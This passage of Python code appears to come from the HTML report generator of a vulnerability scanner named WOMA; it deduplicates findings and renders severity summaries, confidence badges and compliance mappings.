    def _dedupe(vulns: List) -> List[tuple]:
        """Regroupe les findings identiques (même nom+URL+sévérité) → [(vuln, count), ...],
        triés par sévérité décroissante puis par occurrences."""
        sev_order = {'critical': 4, 'high': 3, 'medium': 2, 'low': 1, 'info': 0}
        groups = {}  # clé -> [vuln, count]
        order = []
        for v in vulns:
            sev = str(v.get('severity', 'info')).replace('Severity.', '').lower().strip()
            key = (str(v.get('name', '')).strip(), str(v.get('url', '')).strip(), sev)
            if key in groups:
                groups[key][1] += 1
            else:
                groups[key] = [v, 1]
                order.append(key)
        result = [tuple(groups[k]) for k in order]
        result.sort(key=lambda vc: (sev_order.get(
            str(vc[0].get('severity', 'info')).replace('Severity.', '').lower().strip(), 0),
            vc[1]), reverse=True)
        return result

    def _generate_html(self, results: Dict, lang: str = 'fr') -> str:
        """Génère un rapport HTML"""
        lang = normalize_lang(lang)
        target = results.get('target', 'N/A')
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        vulns = results.get('vulnerabilities', [])
        summary = results.get('summary', {})

        # Recalculer le résumé si absent
        if not summary:
            summary = {'critical': 0, 'high': 0, 'medium': 0, 'low': 0, 'info': 0}
            for v in vulns:
                summary[self._normalize_severity(v.get('severity', 'info'))] += 1

        html = f"""<!DOCTYPE html>
<html lang="{lang}">
<head>
    <meta charset="UTF-8">
    <title>{t('report_title', lang)} WOMA - {html_lib.escape(str(target))}</title>
    <style>
        body {{ background: #0a0f18; color: #d8dce6; font-family: 'Courier New', monospace; padding: 20px; }}
        .critical {{ color: #ff0044; font-weight: bold; }}
        .high {{ color: #ff8c00; font-weight: bold; }}
        .medium {{ color: #ffe600; font-weight: bold; }}
        .low {{ color: #4488ff; font-weight: bold; }}
        .info {{ color: #8a93a6; }}
        .muted {{ color: #5a6478; }}
        .vuln-card {{ background: #1a2332; border-left: 4px solid #00ff41; padding: 15px; margin: 10px 0; border-radius: 5px; }}
        h1, h2, h3 {{ color: #00ff41; }}
        table {{ width: 100%; border-collapse: collapse; margin: 10px 0 25px; }}
        th {{ text-align: left; padding: 10px; background: #161f2e; color: #00f0ff; border: 1px solid #2a3852; }}
        td {{ padding: 10px; border: 1px solid #2a3852; vertical-align: top; }}
        .fix-table th {{ background: #112030; }}
        .fix-table tr:nth-child(even) td {{ background: #131c2b; }}
        .sol-list, .desc-list {{ margin: 6px 0 0; padding-left: 22px; }}
        .sol-list li {{ margin-bottom: 4px; }}
        .desc-list li {{ margin-bottom: 2px; color: #b8c0d0; }}
        .meta {{ color: #8a93a6; }}
        .count-badge {{ background: #2a3852; color: #00f0ff; font-size: 0.7em; padding: 2px 8px; border-radius: 10px; vertical-align: middle; }}
        .conf-badge {{ font-size: 0.7em; padding: 2px 8px; border-radius: 10px; vertical-align: middle; margin-left: 6px; }}
        .conf-confirmed {{ background: #113822; color: #4dff9d; }}
        .conf-probable {{ background: #3a3010; color: #ffd24d; }}
        .conf-heuristic {{ background: #2a3852; color: #8a93a6; }}
        .conf-unrated {{ background: #2a2a2a; color: #777; }}
        .confidence-legend {{ font-size: 0.85em; color: #8a93a6; margin: 8px 0 20px; }}
        .confidence-legend li {{ margin-bottom: 4px; }}
        details.poc {{ margin-top: 12px; background: #0f1826; border: 1px solid #1f3a2a; border-radius: 6px; }}
        details.poc > summary {{ cursor: pointer; padding: 10px 14px; color: #00ff9d; font-weight: bold; user-select: none; }}
        details.poc[open] > summary {{ border-bottom: 1px solid #1f3a2a; }}
        details.poc > *:not(summary) {{ margin: 8px 14px; }}
        .poc-goal {{ color: #c8d0e0; }}
        .poc-steps {{ padding-left: 22px; color: #d8dce6; }}
        .poc-steps li {{ margin-bottom: 10px; }}
        .poc-cmd {{ background: #060b12; color: #7dffb0; border: 1px solid #1a2838; border-radius: 4px;
                   padding: 8px 10px; margin: 6px 0 0; overflow-x: auto; white-space: pre-wrap;
                   word-break: break-all; font-size: 0.9em; }}
        .poc-confirm {{ color: #7dffb0; }}
        .poc-fp {{ color: #ffc04d; }}
    </style>
</head>
<body>
    <h1>🔍 {t('report_title', lang)} WOMA</h1>
    <p><strong>{t('target', lang)} :</strong> {html_lib.escape(str(target))}</p>
    <p><strong>{t('report_date', lang)} :</strong> {timestamp}</p>
    <p><strong>{t('total_vulns', lang)} :</strong> {len(vulns)}</p>

    <h2>📊 {t('executive_summary', lang)}</h2>
    <table>
        <thead>
            <tr><th>{t('critical', lang)}</th><th>{t('high', lang)}</th><th>{t('medium', lang)}</th><th>{t('low', lang)}</th><th>{t('info', lang)}</th></tr>
        </thead>
        <tbody>
            <tr>
                <td class="critical">{summary.get('critical', 0)}</td>
                <td class="high">{summary.get('high', 0)}</td>
                <td class="medium">{summary.get('medium', 0)}</td>
                <td class="low">{summary.get('low', 0)}</td>
                <td class="info">{summary.get('info', 0)}</td>
            </tr>
        </tbody>
    </table>

    {self._generate_confidence_legend(lang)}

    {self._generate_vulns_html(vulns, lang=lang)}

    {self._generate_classification_table(vulns)}

    <hr>
    <p class="meta"><em>{t('generated_by', lang)} — {timestamp}</em></p>
</body>
</html>"""
        return html

    def _generate_vulns_html(self, vulns: List, lang: str = 'fr') -> str:
        """Génère la section des vulnérabilités (dédupliquée, avec PoC d'exploitation)"""
        lang = normalize_lang(lang)
        if not vulns:
            return f"<h2>📋 {t('no_findings', lang)}</h2>"

        grouped = self._dedupe(vulns)
        note = ''
        if len(grouped) < len(vulns):
            note = (f"<p class='meta'>{len(vulns)} findings bruts regroupés en "
                    f"<strong>{len(grouped)} entrées uniques</strong> (les doublons exacts sont fusionnés).</p>")

        html = f"<h2>📋 {t('findings_detail', lang)}</h2>{note}"
        for vuln, count in grouped:
            severity = self._normalize_severity(vuln.get('severity', 'info'))
            name = self._clean_text(vuln.get('name', 'Inconnu'))
            url = self._clean_text(vuln.get('url', 'N/A'))
            cvss = vuln.get('cvss', 'N/A')
            desc_html = self._format_description(vuln.get('description', ''))
            sol_html = self._format_solution(vuln.get('solution', ''))
            badge = f" <span class='count-badge'>×{count}</span>" if count > 1 else ''
            conf_level = score_finding(vuln)
            conf_badge = f" <span class='conf-badge conf-{conf_level}'>{html_lib.escape(confidence_label(conf_level, lang))}</span>"
            poc_html = self._format_poc(vuln)
            compliance_html = self._format_compliance(vuln, lang)

            html += f"""
            <div class="vuln-card">
                <h3 class="{severity}">[{severity.upper()}] {html_lib.escape(name)}{badge}{conf_badge}</h3>
                {desc_html}
                <p><strong>CVSS :</strong> {html_lib.escape(str(cvss))}</p>
                <p><strong>{t('url_target', lang)} :</strong> {html_lib.escape(str(url))}</p>
                <p><strong>{t('solution', lang)} :</strong></p>
                {sol_html}
                {poc_html}
                {compliance_html}
            </div>
            """
        return html

    def _generate_confidence_legend(self, lang: str = 'fr') -> str:
        """Légende des niveaux de confiance affichés sur chaque constat."""
        lang = normalize_lang(lang)
        items = ''
        for level in ('confirmed', 'probable', 'heuristic', 'unrated'):
            items += (f"<li><span class='conf-badge conf-{level}'>{html_lib.escape(confidence_label(level, lang))}</span> "
                      f"— {html_lib.escape(confidence_description(level, lang))}</li>")
        return f"""
    <h3>{html_lib.escape(t('confidence_legend_title', lang))}</h3>
    <ul class="confidence-legend">{items}</ul>"""

    def _format_compliance(self, vuln, lang: str = 'fr') -> str:
        """Génère le bloc de cartographie de conformité (thématique) si la catégorie est mappée."""
        mapping = map_finding(vuln.get('category', ''), lang)
        if not mapping:
            return ''
        lines = ''
        if mapping.get('asvs'):
            lines += f"<li><strong>OWASP ASVS :</strong> {html_lib.escape(mapping['asvs'])}</li>"
        if mapping.get('iso27001'):
            lines += f"<li><strong>ISO 27001 :</strong> {html_lib.escape(mapping['iso27001'])}</li>"
        if mapping.get('pci_dss'):
            lines += f"<li><strong>PCI-DSS :</strong> {html_lib.escape(mapping['pci_dss'])}</li>"
        note = html_lib.escape(mapping.get('uemoa_note', ''))
        return f"""
                <details class="poc">
                    <summary>📑 {html_lib.escape(t('compliance_mapping', lang))}</summary>
                    <ul class="sol-list">{lines}</ul>
                    <p class="poc-fp">{note}</p>
                </details>"""